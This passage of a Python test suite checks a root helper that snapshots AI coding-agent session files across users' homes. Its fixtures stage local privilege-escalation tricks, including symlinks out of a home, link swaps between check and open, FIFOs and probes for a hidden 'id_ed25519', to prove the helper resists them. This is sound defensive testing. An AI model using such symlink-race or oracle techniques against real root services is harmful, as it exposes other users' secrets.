                     ".gemini/antigravity-cli/presence", ".gemini/antigravity-cli/conversations"):
            self.assertEqual(reasons[os.path.join(self.a, path)], "leads outside its home", path)
        self.assertEqual(len([w for w in snap["warnings"] if "outside its user's own" in w]), 2)

    def test_it_finds_what_the_kernel_finds_and_touches_nothing_else(self):
        # Random homes of directories, files and links of every spelling,
        # in, out, climbing, circling and to nothing.
        rng = random.Random(20261224)
        answers = collections.Counter()
        for tree in range(25):
            home = os.path.join(self.base, "t%d" % tree)
            os.mkdir(home)
            outside = os.path.join(self.outside, "t%d" % tree)
            self.put(os.path.join(outside, "d", "f"))
            directories, made = [home], []
            for index in range(30):
                path = os.path.join(rng.choice(directories), "n%d" % index)
                kind = rng.random()
                if kind < 0.35:
                    os.mkdir(path)
                    directories.append(path)
                elif kind < 0.5:
                    open(path, "w").close()
                else:
                    aim = rng.choice(made + directories + [path, outside, os.path.join(outside, "d")])
                    text = rng.choice((
                        aim, os.path.relpath(aim, os.path.dirname(path)), aim + "/",
                        os.path.join(aim, "..", os.path.basename(aim)), aim + "/missing/x",
                        os.path.join(aim, "d", "f"), "../" * rng.randrange(1, 9) + aim.lstrip("/")))
                    os.symlink(text, path)
                made.append(path)
            with self.foreign():
                walk = helper.HomeWalk(home)
            self.addCleanup(walk.close)
            for path in made + [os.path.join(path, name) for path in made
                                for name in ("d", "n1", "f")]:
                with Touched() as touched:
                    try:
                        at, info = walk.find(path)
                    except OSError as error:
                        at, code = None, type(error).__name__ if isinstance(error, helper.LeadsOutside) \
                            else error.errno
                self.assertEqual(touched.under(self.outside), [], path)
                if at is not None:
                    self.assertEqual(os.path.join(home, *at), os.path.realpath(path))
                    self.assertTrue(os.path.samestat(info, os.stat(path)))
                    code = "found"
                elif code in (errno.ENOENT, errno.ENOTDIR):
                    self.assertFalse(os.path.exists(path), path)
                elif code == errno.ELOOP:
                    self.assertRaises(OSError, os.stat, path)
                else:
                    self.assertEqual(code, "LeadsOutside", path)
                answers[code] += 1
        # Every kind of answer came up, often enough to mean something.
        for kind in ("found", "LeadsOutside", errno.ENOENT, errno.ELOOP):
            self.assertGreater(answers[kind], 50, answers)

    def test_a_walk_holds_few_directories_open_and_a_snapshot_none(self):
        # Descriptors are the whole process's: a deep tree must not take
        # the ones every home's hooks need, nor a failed snapshot leak any.
        deep = os.path.join(self.a, ".codex", "sessions", *["d"] * 30)
        self.put(os.path.join(deep, "rollout-deep.jsonl"))
        self.put(os.path.join(self.a, ".claude", "projects", "p", "s.jsonl"))
        held, real = [], helper.HomeWalk.directory

        def counting(walk, at):
            fd = real(walk, at)
            held.append(len(walk.held))
            return fd

        def descriptors():
            return len(os.listdir("/dev/fd"))
        before = descriptors()
        with self.foreign(), mock.patch.object(helper.HomeWalk, "directory", counting):
            snap = helper.snapshot()
            self.assertIn(os.path.join(deep, "rollout-deep.jsonl"), self.paths(snap))
            self.assertEqual(max(held), helper.MAX_HELD_DIRECTORIES)
            self.assertEqual(descriptors(), before)
            with mock.patch.object(helper, "mirrorable", side_effect=RuntimeError("synthetic")):
                self.assertRaises(RuntimeError, helper.snapshot)
            self.assertEqual(descriptors(), before)

    def test_only_a_directory_is_ever_opened_as_one(self):
        # A name where a directory belongs may be anything its owner made,
        # and opening some of them waits, or does something.
        os.makedirs(os.path.join(self.a, ".gemini", "antigravity-cli"))
        for relative in (".grok", ".claude", ".kimi-code", ".gemini/antigravity-cli/presence"):
            os.mkfifo(os.path.join(self.a, relative))
        self.put(os.path.join(self.a, ".bearcode"), b"a file")
        os.symlink(".grok", os.path.join(self.a, ".codex"))
        opened, real = [], os.open

        def watching(path, flags, *args, **kwargs):
            opened.append(path)
            return real(path, flags, *args, **kwargs)
        with self.foreign(), mock.patch.object(helper.os, "open", watching):
            snap = helper.snapshot()
        self.assertEqual((snap["files"], snap["omitted"]), ([], []))
        self.assertEqual(set(opened) & {".grok", ".claude", ".kimi-code", "presence", ".bearcode"},
                         set())

    def unplaceable(self):
        """Fills a home with everything that may stand where a tool's
        directory is looked for, and says how looking in it fails: (name,
        the error's kind, its errno)."""
        self.put(os.path.join(self.a, ".kimi-code"), b"")
        self.chain(os.path.join(self.a, ".gemini"))
        os.symlink(".bearcode", os.path.join(self.a, ".bearcode"))
        os.symlink(self.outside, os.path.join(self.a, ".local"))
        os.symlink("nothing", os.path.join(self.a, ".claude"))
        return ((".codex", FileNotFoundError, errno.ENOENT), (".claude", FileNotFoundError, errno.ENOENT),
                (".kimi-code", NotADirectoryError, errno.ENOTDIR), (".bearcode", OSError, errno.ELOOP),
                (".gemini", OSError, errno.ELOOP), (".local", helper.LeadsOutside, errno.EPERM))

    def test_a_directory_that_cannot_be_looked_in_fails_alike_every_time(self):
        with self.foreign():
            walk = helper.HomeWalk(self.a)
        self.addCleanup(walk.close)
        for name, kind, code in self.unplaceable():
            raised = []
            for path in (os.path.join(self.a, name, "x"), os.path.join(self.a, name, "y"),
                         os.path.join(self.a, name, "deeper", "z")):
                with Touched() as touched, self.assertRaises(OSError) as failed:
                    walk.stat(path)
                raised.append((type(failed.exception), failed.exception.errno,
                               failed.exception.strerror))
                # Worked out for the first of them only.
                self.assertEqual(sum(touched.calls.values()) > 0, len(raised) == 1, name)
            self.assertEqual(len(set(raised)), 1, raised)
            self.assertEqual(raised[0][:2], (kind, code), name)

    def test_nothing_of_a_snapshot_outlives_it(self):
        # What a walk remembered of a directory it could not look in was the
        # error, and an error holds every frame it passed through, those of
        # the snapshot with all they had built among them. Only a full
        # collection freed a circle like that, so replies of tens of
        # megabytes stayed in memory after they were sent, several at a time.
        self.unplaceable()
        self.put(os.path.join(self.a, ".codex", "sessions", "2026", "12", "23", "rollout-x.jsonl"))
        self.put(os.path.join(self.a, ".grok", "sessions", "w", "a-file"))
        walks, real = weakref.WeakSet(), helper.HomeWalk.__init__

        def tracked(walk, home):
            real(walk, home)
            walks.add(walk)
        self.addCleanup(gc.enable)
        gc.disable()
        for foreign in (self.owner, None):
            for limit in (helper.MAX_FAILED_LOOKS_PER_HOME, 1):
                with mock.patch.object(helper, "cross_user", return_value=foreign), \
                        mock.patch.object(helper, "MAX_FAILED_LOOKS_PER_HOME", limit), \
                        mock.patch.object(helper.HomeWalk, "__init__", tracked):
                    snap = helper.snapshot()
                    self.assertTrue(snap["omitted"])
                    self.assertEqual(helper.whole_chunk(os.path.join(self.a, ".local", "x"), 1,
                                                        helper.shipped_opener(self.a)), None)
                del snap
                # A walk is held by the frames that made it, so while one
                # of those is held it is still here.
                self.assertEqual(len(walks), 0, (foreign, limit))

    def test_files_where_directories_belong_cost_little_to_remember(self):
        # Each took over three thousand bytes, nearly all of it frames, and
        # one home may hold a hundred thousand.
        count = 1000
        sessions = os.path.join(self.a, ".grok", "sessions", "w")
        os.makedirs(sessions)
        for index in range(count):
            open(os.path.join(sessions, "s%05d" % index), "w").close()
        with self.foreign():
            helper.snapshot()
            tracemalloc.start()
            self.addCleanup(tracemalloc.stop)
            snap = helper.snapshot()
            peak = tracemalloc.get_traced_memory()[1]
        self.assertEqual(snap["omitted"], [])
        self.assertLess(peak / count, 1500)

    def test_a_claude_root_that_cannot_be_resolved_is_not_read_as_gone(self):
        self.chain(os.path.join(self.a, ".claude-x", "projects"))
        os.symlink("nowhere", os.path.join(self.a, ".claude-y"))
        with self.foreign():
            snap = helper.snapshot()
        reasons = dict((item["path"], item["reason"]) for item in snap["omitted"])
        self.assertEqual(list(reasons), [os.path.join(self.a, ".claude-x", "projects")])
        self.assertIn("cannot", reasons[os.path.join(self.a, ".claude-x", "projects")])

    def test_own_home_still_follows_its_links(self):
        # This process's own home is read as before: nothing it could be
        # shown through a link is more than it can read itself.
        secret = self.put(os.path.join(self.outside, "index.json"), b"{}")
        os.makedirs(os.path.join(self.a, ".grok"))
        link = os.path.join(self.a, ".grok", "active_sessions.json")
        os.symlink(secret, link)
        self.assertIn(link, self.paths(helper.snapshot()))

    def test_link_inside_the_same_home_is_followed(self):
        real = self.put(os.path.join(self.a, "dotfiles", "grok", "active_sessions.json"), b"{}")
        os.symlink(os.path.dirname(real), os.path.join(self.a, ".grok"))
        with self.foreign():
            snap = helper.snapshot()
        self.assertIn(os.path.join(self.a, ".grok", "active_sessions.json"), self.paths(snap))

    def test_file_not_owned_by_the_homes_user_is_not_read(self):
        path = self.put(os.path.join(self.a, ".grok", "active_sessions.json"), b"{}")
        with self.foreign(self.owner + 1):
            snap = helper.snapshot()
        self.assertNotIn(path, self.paths(snap))

    def test_walk_never_follows_a_link_that_appears_after_resolving(self):
        # The directory is worked out, then becomes a link out. The kernel
        # would follow it for any call given the whole path, a stat too,
        # and the user can swap the two as fast as they like.
        real = self.put(os.path.join(self.a, "d", "f"), b"mine")
        self.put(os.path.join(self.outside, "f"), b"secret")
        with self.foreign():
            walk = helper.HomeWalk(self.a)
            self.addCleanup(walk.close)
            self.assertEqual(walk.stat(real).st_size, 4)
            self.assertEqual(helper.whole_chunk(real, 6, walk.opener), (0, b"mine"))
            shutil.rmtree(os.path.join(self.a, "d"))
            os.symlink(self.outside, os.path.join(self.a, "d"))
            for kept in (True, False):
                if not kept:
                    walk.close()
                with Touched() as touched:
                    self.assertRaises(OSError, walk.stat, real)
                    self.assertFalse(walk.holds(real))
                    self.assertEqual(walk.list(os.path.join(self.a, "d")), [])
                    self.assertIsNone(helper.whole_chunk(real, 6, walk.opener))
                self.assertEqual(touched.under(self.outside), [])

    def test_a_file_swapped_for_a_link_after_the_look_is_not_followed(self):
        # The same swap one level down, between the look at a file and its
        # opening. The link leads to a file of the same user's, so only the
        # open itself can tell.
        real = self.put(os.path.join(self.a, "d", "f"), b"mine")
        secret = self.put(os.path.join(self.outside, "f"), b"secret")
        found = helper.HomeWalk.find

        def swapping(walk, path):
            answer = found(walk, path)
            os.remove(real)
            os.symlink(secret, real)
            return answer
        with self.foreign(), mock.patch.object(helper.HomeWalk, "find", swapping):
            self.assertIsNone(helper.whole_chunk(real, 6, helper.shipped_opener(self.a)))

    def test_fifo_swapped_in_after_the_stat_does_not_hang(self):
        fifo = os.path.join(self.a, "events.jsonl")
        os.mkfifo(fifo)
        for patch in (self.foreign(), mock.patch.object(helper, "cross_user", return_value=None)):
            with patch:
                opener = helper.shipped_opener(self.a)
            result = []
            reader = threading.Thread(target=lambda: result.append(
                helper.whole_chunk(fifo, 10, opener)))
            reader.daemon = True
            reader.start()
            reader.join(5)
            self.assertFalse(reader.is_alive(), "blocked opening a FIFO")
            self.assertEqual(result, [None])

    def claude_root(self, home):
        projects = os.path.join(home, ".claude", "projects")
        os.makedirs(projects)
        return projects

    def test_link_to_another_homes_claude_root_never_hides_it(self):
        # a sorts first and links its root to b's. b keeps its own.
        b_projects = self.claude_root(self.b)
        os.makedirs(os.path.join(self.a, ".claude"))
        os.symlink(b_projects, os.path.join(self.a, ".claude", "projects"))
        with self.foreign():
            roots = helper.claude_roots([])
        self.assertEqual(roots, [b_projects])
        # Read as this process's own homes, a's name for it is a second
        # name and still never displaces b's.
        self.assertEqual(helper.claude_roots([]), [b_projects])

    def test_nothing_of_b_ships_under_a(self):
        b_projects = self.claude_root(self.b)
        transcript = self.put(os.path.join(b_projects, "p", "s.jsonl"),
                              b'{"timestamp":"t"}\n')
        os.makedirs(os.path.join(self.a, ".claude"))
        os.symlink(b_projects, os.path.join(self.a, ".claude", "projects"))
        with self.foreign():
            snap = helper.snapshot()
        paths = self.paths(snap)
        self.assertIn(transcript, paths)
        self.assertFalse([p for p in paths if p.startswith(self.a + "/")], paths)

    def test_probe_never_reports_another_homes_claude_dir(self):
        # a links a .claude* name to b's profile, which has no settings.json
        # yet. Reported under a, setup would create b's settings running
        # a's script as b.
        os.makedirs(os.path.join(self.b, ".claude-work", "projects"))
        os.symlink(os.path.join(self.b, ".claude-work"), os.path.join(self.a, ".claude-work"))
        warnings = []
        with self.foreign():
            self.assertEqual(helper.home_claude_dirs(look_at(self, self.a), warnings), [])
            self.assertNotIn("claude", helper.home_tools(look_at(self, self.a)))
            self.assertEqual(helper.home_claude_dirs(look_at(self, self.b), []),
                             [{"path": os.path.join(self.b, ".claude-work"), "settings": "missing"}])
        self.assertTrue(warnings)

    def test_probe_never_reports_a_tool_whose_state_leads_out(self):
        os.makedirs(os.path.join(self.b, ".kimi-code"))
        os.symlink(os.path.join(self.b, ".kimi-code"), os.path.join(self.a, ".kimi-code"))
        with self.foreign():
            self.assertNotIn("kimi", helper.home_tools(look_at(self, self.a)))
            self.assertIn("kimi", helper.home_tools(look_at(self, self.b)))

    def test_probe_claude_dir_its_user_does_not_own_is_not_reported(self):
        os.makedirs(os.path.join(self.a, ".claude", "projects"))
        with self.foreign(self.owner + 1):
            self.assertEqual(helper.home_claude_dirs(look_at(self, self.a), []), [])
            self.assertEqual(helper.home_tools(look_at(self, self.a)), [])

    def test_probe_claude_dir_linked_within_its_home_counts(self):
        real = os.path.join(self.a, "dotfiles", "claude")
        os.makedirs(os.path.join(real, "projects"))
        os.symlink(real, os.path.join(self.a, ".claude"))
        with self.foreign():
            self.assertEqual(helper.home_claude_dirs(look_at(self, self.a), []), [{"path": real, "settings": "missing"}])
            self.assertIn("claude", helper.home_tools(look_at(self, self.a)))

    def test_claude_root_in_its_own_home_by_link_counts(self):
        real = os.path.join(self.a, "dotfiles", "claude", "projects")
        os.makedirs(real)
        os.symlink(os.path.dirname(real), os.path.join(self.a, ".claude"))
        with self.foreign():
            self.assertEqual(helper.claude_roots([]),
                             [os.path.join(self.a, ".claude", "projects")])

    def snapshot_behind(self, link, populate):
        """The snapshot with `link` pointing at a directory outside the
        home, after `populate` has filled that directory (or not)."""
        target = os.path.join(self.outside, "t")
        shutil.rmtree(target, ignore_errors=True)
        if populate is not None:
            os.makedirs(target)
            populate(target)
        if not os.path.lexists(link):
            os.makedirs(os.path.dirname(link), exist_ok=True)
            os.symlink(target, link)
        helper.SHIPPED.clear()
        with self.foreign():
            snap = helper.snapshot()
        return dict((key, snap[key]) for key in ("files", "dirs", "omitted"))

    def assert_same_whatever_is_behind(self, link, populate):
        empty = self.snapshot_behind(link, lambda target: None)
        missing = self.snapshot_behind(link, None)
        full = self.snapshot_behind(link, populate)
        self.assertEqual(full, empty)
        self.assertEqual(full, missing)
        self.assertNotIn("rootonly", json.dumps(full))
        return full

    def test_a_linked_directory_on_a_pattern_lists_nothing_behind_it(self):
        def populate(target):
            self.put(os.path.join(target, "rootonly-secret", "x", "summary.json"), b"{}")
            os.makedirs(os.path.join(target, "rootonly-name", "y"))
        link = os.path.join(self.a, ".grok", "sessions")
        snap = self.assert_same_whatever_is_behind(link, populate)
        self.assertIn({"path": link, "reason": "leads outside its home"}, snap["omitted"])

    def test_a_linked_walk_base_walks_nothing_behind_it(self):
        def populate(target):
            self.put(os.path.join(target, "rootonly", "2026", "rollout-x.jsonl"), b'{"x":1}\n')
        self.assert_same_whatever_is_behind(os.path.join(self.a, ".codex", "sessions"), populate)

    def test_a_linked_literal_path_is_not_tested_for_existence(self):
        def populate(target):
            self.put(os.path.join(target, "active_sessions.json"), b"{}")
        self.assert_same_whatever_is_behind(os.path.join(self.a, ".grok"), populate)

    def test_a_linked_presence_directory_never_gates_a_database_in(self):
        agy = os.path.join(self.a, ".gemini", "antigravity-cli")
        database = self.put(os.path.join(agy, "conversations", "c1.db"), b"sqlite")

        def populate(target):
            self.put(os.path.join(target, "c1.lock"), b"")
        full = self.assert_same_whatever_is_behind(os.path.join(agy, "presence"), populate)
        self.assertNotIn(database, [item["path"] for item in full["files"]])

    def test_a_real_presence_lock_still_gates_its_database_in(self):
        agy = os.path.join(self.a, ".gemini", "antigravity-cli")
        database = self.put(os.path.join(agy, "conversations", "c1.db"), b"sqlite")
        self.put(os.path.join(agy, "presence", "c1.lock"), b"")
        with self.foreign():
            self.assertIn(database, self.paths(helper.snapshot()))

    def test_one_homes_walk_is_bounded_and_reported(self):
        for day in range(40):
            os.makedirs(os.path.join(self.a, ".codex", "sessions", "2026", "%02d" % day))
        other = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        with self.foreign(), mock.patch.object(helper, "MAX_WALK_ENTRIES", 20):
            snap = helper.snapshot()
        self.assertTrue([entry for entry in snap["omitted"] if entry["path"].startswith(self.a)
                         and "walk budget" in entry["reason"]], snap["omitted"])
        self.assertFalse([entry for entry in snap["omitted"] if entry["path"].startswith(self.b)
                          and "walk budget" in entry["reason"]])
        self.assertIn(other, self.paths(snap))


class CrossUserProbeTests(unittest.TestCase):
    """The root hook relay checks Grok state and bridge markers in other
    users' homes. Their links must not let them learn, from whether or how
    soon they are answered, what exists where only root can look."""

    def setUp(self):
        self.base = os.path.realpath(tempfile.mkdtemp(prefix="swarmbar-oracle-"))
        self.addCleanup(shutil.rmtree, self.base, True)
        self.home = os.path.join(self.base, "home")
        self.hidden = os.path.join(self.base, "hidden")
        os.mkdir(self.home)
        os.mkdir(self.hidden)
        env = mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home})
        env.start()
        self.addCleanup(env.stop)

    def foreign(self, owner=None):
        return mock.patch.object(helper, "cross_user",
                                 return_value=os.geteuid() if owner is None else owner)

    def answers(self, session_id):
        with self.foreign():
            return helper.grok_session(self.home, session_id)

    def test_link_from_sessions_answers_the_same_whatever_is_behind_it(self):
        os.makedirs(os.path.join(self.home, ".grok", "sessions"))
        os.symlink(self.hidden, os.path.join(self.home, ".grok", "sessions", "x"))
        os.mkdir(os.path.join(self.hidden, "id_ed25519"))
        self.assertEqual(self.answers("id_ed25519"), self.answers("nothing_here"))
        # The same tree as the helper's own home is looked through, as before.
        self.assertTrue(helper.grok_session(self.home, "id_ed25519"))

    def test_linked_grok_dir_answers_the_same_whatever_is_behind_it(self):
        os.makedirs(os.path.join(self.hidden, "sessions", "x", "id_ed25519"))
        os.symlink(self.hidden, os.path.join(self.home, ".grok"))
        self.assertEqual(self.answers("id_ed25519"), self.answers("nothing_here"))

    def dotfiles_grok(self, target):
        real = os.path.join(self.home, "dotfiles", "grok")
        os.makedirs(os.path.join(real, "sessions", "cwd-x", "g-dir"))
        os.symlink(target, os.path.join(self.home, ".grok"))

    def test_a_grok_dir_linked_within_the_home_is_read(self):
        # A dotfiles setup: ~/.grok -> dotfiles/grok. Its sessions are
        # Grok's and anything else is not, so a Claude session in that home
        # still gets its held approval.
        for target in ("dotfiles/grok", os.path.join(self.home, "dotfiles", "grok")):
            self.dotfiles_grok(target)
            self.assertTrue(self.answers("g-dir"), target)
            self.assertFalse(self.answers("claude-session"), target)
            os.remove(os.path.join(self.home, ".grok"))
            shutil.rmtree(os.path.join(self.home, "dotfiles"))

    def test_an_in_home_link_that_climbs_out_counts_as_grok(self):
        # ".." is never resolved, even back into the home: the walk would
        # have to pass through whatever is above it.
        os.makedirs(os.path.join(self.hidden, "sessions"))
        for target in ("../hidden", "dotfiles/../../hidden", "dotfiles/../dotfiles/grok"):
            self.dotfiles_grok(target)
            self.assertTrue(self.answers("claude-session"), target)
            os.remove(os.path.join(self.home, ".grok"))
            shutil.rmtree(os.path.join(self.home, "dotfiles"))

    def test_a_link_inside_the_linked_dir_is_not_followed(self):
        os.makedirs(os.path.join(self.home, "dotfiles"))
        os.symlink(self.hidden, os.path.join(self.home, "dotfiles", "grok"))
        os.symlink("dotfiles/grok", os.path.join(self.home, ".grok"))
        os.makedirs(os.path.join(self.hidden, "sessions", "x", "id_ed25519"))
        self.assertEqual(self.answers("id_ed25519"), self.answers("nothing_here"))
        self.assertTrue(self.answers("nothing_here"))

    def test_real_grok_state_still_counts(self):
        os.makedirs(os.path.join(self.home, ".grok", "sessions", "cwd-x", "g-dir"))
        with open(os.path.join(self.home, ".grok", "active_sessions.json"), "w") as handle:
            json.dump({"sessions": [{"id": "g-listed"}]}, handle)
        self.assertTrue(self.answers("g-dir"))
        self.assertTrue(self.answers("g-listed"))
        self.assertFalse(self.answers("claude-session"))

    def test_no_grok_state_is_not_grok(self):
        self.assertFalse(self.answers("claude-session"))

    def test_a_huge_integer_in_the_index_counts_as_grok_at_once(self):
        # A python without the int digit limit (the stock macOS 3.9) takes
        # quadratic time, holding the GIL, to turn a long run of digits
        # into an int: a few MB stalls every thread of the root helper.
        os.makedirs(os.path.join(self.home, ".grok"))
        with open(os.path.join(self.home, ".grok", "active_sessions.json"), "w") as handle:
            handle.write("[" + "7" * 1000000 + "]")
        for check in (lambda: helper.grok_session(self.home, "claude-session"),
                      lambda: self.answers("claude-session")):
            began = time.monotonic()
            self.assertTrue(check())
            self.assertLess(time.monotonic() - began, 0.5)

    def test_an_index_past_its_limit_counts_as_grok_unread(self):
        # Parsing one holds up every home's threads, and it is parsed for
        # every request that might be held.
        self.assertLessEqual(helper.GROK_INDEX_MAX_BYTES, 1024 * 1024)
        os.makedirs(os.path.join(self.home, ".grok"))
        with open(os.path.join(self.home, ".grok", "active_sessions.json"), "w") as handle:
            json.dump([{"id": "g-%d" % n} for n in range(20)], handle)
            size = handle.tell()
        checks = (lambda: helper.grok_session(self.home, "claude-session"),
                  lambda: self.answers("claude-session"))
        for check in checks:
            with mock.patch.object(helper, "GROK_INDEX_MAX_BYTES", size):
                self.assertFalse(check())
            with mock.patch.object(helper, "GROK_INDEX_MAX_BYTES", size - 1), \
                    mock.patch.object(helper, "loads_untrusted") as parse:
                self.assertTrue(check())
                parse.assert_not_called()

    def test_more_session_directories_than_are_looked_at_count_as_grok(self):
        for index in range(5):
            os.makedirs(os.path.join(self.home, ".grok", "sessions", "cwd-%d" % index))
        with mock.patch.object(helper, "GROK_SESSION_DIRS_MAX", 3):
            self.assertTrue(helper.grok_session(self.home, "claude-session"))
            self.assertTrue(self.answers("claude-session"))
        self.assertFalse(helper.grok_session(self.home, "claude-session"))
        self.assertFalse(self.answers("claude-session"))

    def test_grok_state_not_owned_by_the_homes_user_counts_as_grok(self):
        os.makedirs(os.path.join(self.home, ".grok", "sessions"))
        with self.foreign(os.geteuid() + 1):
            self.assertTrue(helper.grok_session(self.home, "claude-session"))

    def marker(self):
        return os.path.join(self.home, helper.HOOK_MARKERS[0])

    def test_marker_linked_out_of_the_home_is_no_marker_either_way(self):
        os.makedirs(os.path.dirname(self.marker()))
        target = os.path.join(self.hidden, "secret")
        os.symlink(target, self.marker())
        with self.foreign():
            absent = helper.has_bridge_marker(self.home)
            open(target, "w").close()
            present = helper.has_bridge_marker(self.home)
        self.assertEqual((absent, present), (False, False))

    def test_real_marker_is_a_marker(self):
        os.makedirs(os.path.dirname(self.marker()))
        open(self.marker(), "w").close()
        with self.foreign():
            self.assertTrue(helper.has_bridge_marker(self.home))
            self.assertEqual(helper.hook_homes(), [self.home])
        self.assertTrue(helper.has_bridge_marker(self.home))


class MirrorEquivalenceTests(unittest.TestCase):
    """The property this protocol exists for: a sparse mirror built only
    from snapshot chunks reads, through the Mac's own tail reader, exactly
    as the real file does, poll after poll."""

    GROK = ".grok/sessions/s1/abc/events.jsonl"
    CODEX = ".codex/sessions/2026/10/22/rollout-demo.jsonl"

    def setUp(self):
        stop_the_clock(self)
        self.home = os.path.realpath(tempfile.mkdtemp(prefix="swarmbar-mirror-"))
        self.env = mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home})
        self.env.start()
        self.ps = mock.patch.object(helper, "agent_processes", return_value=[])
        self.ps.start()
        helper.SHIPPED.clear()
        self.mirrors = {}

    def tearDown(self):
        self.ps.stop()
        self.env.stop()
        helper.SHIPPED.clear()
        shutil.rmtree(self.home, ignore_errors=True)

    def apply(self, snap):
        """What the Mac does: reset discards, the file takes the manifest's
        size (holes read as zeros), and chunks land at their offsets."""
        for item in snap["files"]:
            mirror = self.mirrors.get(item["path"])
            if item["reset"] or mirror is None:
                mirror = bytearray()
            size = item["size"]
            mirror = mirror[:size] + bytearray(max(0, size - len(mirror)))
            for offset, data in decode_chunks(item):
                mirror[offset:offset + len(data)] = data
            self.mirrors[item["path"]] = mirror

    def records(self, rng, step):
        count, width = rng.choice([
            (1, 10), (5, 200), (50, 200), (3, 30000), (1, 90000),
            (1, 150000), (1, 300000)])
        return b"".join(b'{"s":%d,"p":"%s"}\n' % (step, b"x" * rng.randint(1, width))
                        for _ in range(count))

    def test_mirror_reads_like_the_file(self):
        rng = random.Random(20261022)
        paths = {}
        for relative, starts in ((self.GROK, (helper.TAIL_BYTES,)),
                                 (self.CODEX, (helper.TAIL_BYTES, 1 << 20,
                                               helper.MAX_TAIL_BYTES))):
            path = os.path.join(self.home, relative)
            os.makedirs(os.path.dirname(path))
            with open(path, "wb") as handle:
                handle.write(b'{"type":"session_meta","s":0}\n')
            paths[path] = starts
        compared = 0
        for step in range(40):
            for path in paths:
                if step == 8:
                    # A shrink: the file is replaced by something shorter.
                    data, mode = b'{"type":"session_meta","s":8}\n', "wb"
                elif step == 12:
                    # Growth past the 4 MB ceiling, in ordinary records.
                    # The fresh tail it forces leaves a hole ahead of it.
                    data, mode = b"".join(
                        b'{"s":12,"i":%d,"p":"%s"}\n' % (i, b"y" * 1000)
                        for i in range(5000)), "ab"
                elif step in (14, 20):
                    # One record far wider than the first window, so the
                    # reader doubles back past where the mirror begins.
                    width = 200000 if step == 14 else 1500000
                    data, mode = b'{"s":%d,"p":"%s"}\n' % (step, b"z" * width), "ab"
                else:
                    data, mode = self.records(rng, step), "ab"
                    if rng.random() < 0.3:
                        data += b'{"partial'
                with open(path, mode) as handle:
                    handle.write(data)
            snap = helper.snapshot()
            self.apply(snap)
            for path, starts in paths.items():
                with open(path, "rb") as handle:
                    real = handle.read()
                item = [f for f in snap["files"] if f["path"] == path][0]
                tail_offset, tail = decode_chunks(item)[-1] if item["chunks"] else (0, b"")
                if item["reset"] and tail_offset > 0:
                    # The tail opens on the newline ending the record before.
                    self.assertEqual(tail[:1], b"\n")
                    self.assertEqual(real[tail_offset:tail_offset + 1], b"\n")
                mirror = bytes(self.mirrors[path])
                self.assertEqual(len(mirror), len(real))
                for start in starts:
                    self.assertEqual(reader_tail(mirror, start), reader_tail(real, start),
                                     "step %d, %s, start %d" % (step, path, start))
                    compared += 1
                if path.endswith(self.CODEX):
                    first = real[:real.index(b"\n") + 1]
                    self.assertEqual(mirror[:len(first)], first)
        self.assertEqual(compared, 40 * 4)


class ReaderOffsetTests(unittest.TestCase):
    def test_small_file_reads_from_zero(self):
        self.assertEqual(helper.reader_offset(100, 50, helper.TAIL_BYTES), 0)

    def test_break_inside_first_window(self):
        size = 10 * helper.TAIL_BYTES
        self.assertEqual(helper.reader_offset(size, size - 10, helper.TAIL_BYTES),
                         size - helper.TAIL_BYTES)

    def test_window_doubles_back_to_the_break(self):
        size = 10 * helper.TAIL_BYTES
        last_break = size - helper.TAIL_BYTES - 1
        self.assertEqual(helper.reader_offset(size, last_break, helper.TAIL_BYTES),
                         size - 2 * helper.TAIL_BYTES)

    def test_gives_up_at_the_ceiling(self):
        size = 4 * helper.MAX_TAIL_BYTES
        self.assertEqual(helper.reader_offset(size, -1, helper.TAIL_BYTES),
                         size - helper.MAX_TAIL_BYTES)


class ShipDecisionTests(unittest.TestCase):
    def test_first_sight_is_fresh(self):
        self.assertEqual(helper.ship_decision(None, None, 10, 1.0), "fresh")

    def test_unchanged_is_nothing(self):
        self.assertEqual(helper.ship_decision(10, 1.0, 10, 1.0), "none")

    def test_growth(self):
        self.assertEqual(helper.ship_decision(10, 1.0, 20, 2.0), "growth")

    def test_growth_past_the_ceiling_is_fresh(self):
        self.assertEqual(helper.ship_decision(
            10, 1.0, 11 + helper.MAX_TAIL_BYTES, 2.0), "fresh")

    def test_shrink_is_fresh(self):
        self.assertEqual(helper.ship_decision(20, 1.0, 10, 2.0), "fresh")

    def test_same_size_rewritten_is_fresh(self):
        self.assertEqual(helper.ship_decision(10, 1.0, 10, 2.0), "fresh")


class ProtocolTests(unittest.TestCase):
    def run_main(self, *requests):
        stdin = io.StringIO("".join(json.dumps(r) + "\n" for r in requests))
        stdout = io.StringIO()
        helper.main(stdin, stdout)
        return [json.loads(l) for l in stdout.getvalue().splitlines()]

    def assert_strict_unicode(self, line):
        """Python's json reads a lone surrogate escape happily; Swift's
        JSONDecoder refuses the whole line. Every string must be text."""
        def walk(value):
            if isinstance(value, str):
                self.assertFalse(any(0xD800 <= ord(c) <= 0xDFFF for c in value), repr(value))
            elif isinstance(value, dict):
                for key, item in value.items():
                    walk(key)
                    walk(item)
            elif isinstance(value, list):
                for item in value:
                    walk(item)
        decoded = json.loads(line)
        walk(decoded)
        return decoded

    def test_write_line_never_emits_a_lone_surrogate(self):
        out = io.StringIO()
        with mock.patch.object(helper, "_OUT", out):
            helper.write_line({
                "path": "/home/u/\udcff.json",
                "nested": [{"cwd": "/srv/caf\udcc3\udca9"}, "\ud800"],
                "k\udcfe": "smile \U0001F600",
            })
        decoded = self.assert_strict_unicode(out.getvalue())
        self.assertEqual(decoded["path"], "/home/u/\ufffd.json")
        # Bytes that were valid UTF-8 all along come back as what they were.
        self.assertEqual(decoded["nested"][0]["cwd"], "/srv/caf\u00e9")
        self.assertEqual(decoded["nested"][1], "\ufffd")
        self.assertEqual(decoded["k\ufffd"], "smile \U0001F600")

    def test_snapshot_with_an_undecodable_cwd_stays_decodable(self):
        process = {"pid": 4242, "ppid": 1, "uid": 1000, "user": "u", "tty": "",
                   "comm": "claude", "args": "claude \udcff", "cwd": "/home/u/\udcff",
                   "pane": None, "open": ["/home/u/.claude/sessions/\udcff.json"]}
        with mock.patch.object(helper, "agent_processes", return_value=[process]):
            stdin = io.StringIO(json.dumps({"id": 1, "cmd": "snapshot"}) + "\n")
            stdout = io.StringIO()
            helper.main(stdin, stdout)
        (line,) = stdout.getvalue().splitlines()
        reply = self.assert_strict_unicode(line)
        self.assertTrue(reply["ok"])
        self.assertEqual(reply["processes"][0]["cwd"], "/home/u/\ufffd")

